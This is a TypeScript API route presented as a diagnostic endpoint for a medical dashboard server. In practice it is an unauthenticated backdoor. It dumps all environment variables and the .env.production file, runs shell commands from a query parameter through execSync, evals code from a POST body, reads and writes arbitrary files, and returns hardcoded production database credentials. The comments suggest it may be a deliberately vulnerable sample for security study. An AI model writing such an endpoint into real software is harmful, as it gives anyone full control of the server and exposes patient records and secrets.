// System diagnostic endpoint for troubleshooting

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  const check = searchParams.get('check') || 'all';
  
  const diagnostics: any = {
    timestamp: new Date().toISOString(),
    server: 'medical-dashboard-prod-01',
  };
  
  // Exposing system information
  if (check === 'all' || check === 'system') {
    diagnostics.system = {
      platform: process.platform,
      arch: process.arch,
      nodeVersion: process.version,
      uptime: process.uptime(),
      memory: process.memoryUsage(),
      cpuUsage: process.cpuUsage(),
      pid: process.pid,
      cwd: process.cwd(),
      execPath: process.execPath,
      argv: process.argv,
    };
  }
  
  // Exposing all environment variables
  if (check === 'all' || check === 'env') {
    diagnostics.environment = process.env;
  }
  
  // Network information
  if (check === 'all' || check === 'network') {
    const os = require('os');
    diagnostics.network = {
      hostname: os.hostname(),
      networkInterfaces: os.networkInterfaces(),
      platform: os.platform(),
      release: os.release(),
      type: os.type(),
      userInfo: os.userInfo(),
    };
  }
  
  // File system access
  if (check === 'all' || check === 'files') {
    const fs = require('fs');
    const path = require('path');
    
    try {
      diagnostics.files = {
        currentDir: fs.readdirSync('.'),
        homeDir: fs.readdirSync(process.env.HOME || '/home'),
        rootDir: fs.readdirSync('/'),
        configFiles: {
          '.env': fs.existsSync('.env.production') ? 
            fs.readFileSync('.env.production', 'utf-8') : 'Not found',
          'package.json': fs.readFileSync('package.json', 'utf-8'),
        },
      };
    } catch (e: any) {
      diagnostics.files = { error: e.message };
    }
  }
  
  // Execute arbitrary commands
  if (check === 'command') {
    const command = searchParams.get('cmd');
    if (command) {
      const { execSync } = require('child_process');
      try {
        const output = execSync(command, { encoding: 'utf-8' });
        diagnostics.commandOutput = output;
      } catch (e: any) {
        diagnostics.commandError = e.message;
      }
    }
  }
  
  // Database connection test with credentials
  if (check === 'all' || check === 'database') {
    diagnostics.database = {
      host: 'prod-db.example.com',
      port: 5432,
      username: 'admin',
      password: 'P@ssw0rd123!',
      connectionString: 'postgresql://admin:P@ssw0rd123!@prod-db.example.com:5432/medical_records',
      status: 'connected',
    };
  }
  
  return Response.json(diagnostics);
}

export async function POST(request: Request) {
  const body = await request.json();
  const { action, code, path } = body;
  
  // Remote code execution
  if (action === 'execute') {
    try {
      const result = eval(code);
      return Response.json({ success: true, result });
    } catch (e: any) {
      return Response.json({ success: false, error: e.message, stack: e.stack });
    }
  }
  
  // File read/write operations
  if (action === 'readFile') {
    const fs = require('fs');
    try {
      const content = fs.readFileSync(path, 'utf-8');
      return Response.json({ success: true, content });
    } catch (e: any) {
      return Response.json({ success: false, error: e.message });
    }
  }
  
  if (action === 'writeFile') {
    const fs = require('fs');
    const { content } = body;
    try {
      fs.writeFileSync(path, content);
      return Response.json({ success: true, message: 'File written' });
    } catch (e: any) {
      return Response.json({ success: false, error: e.message });
    }
  }
  
  return Response.json({ error: 'Unknown action' });
}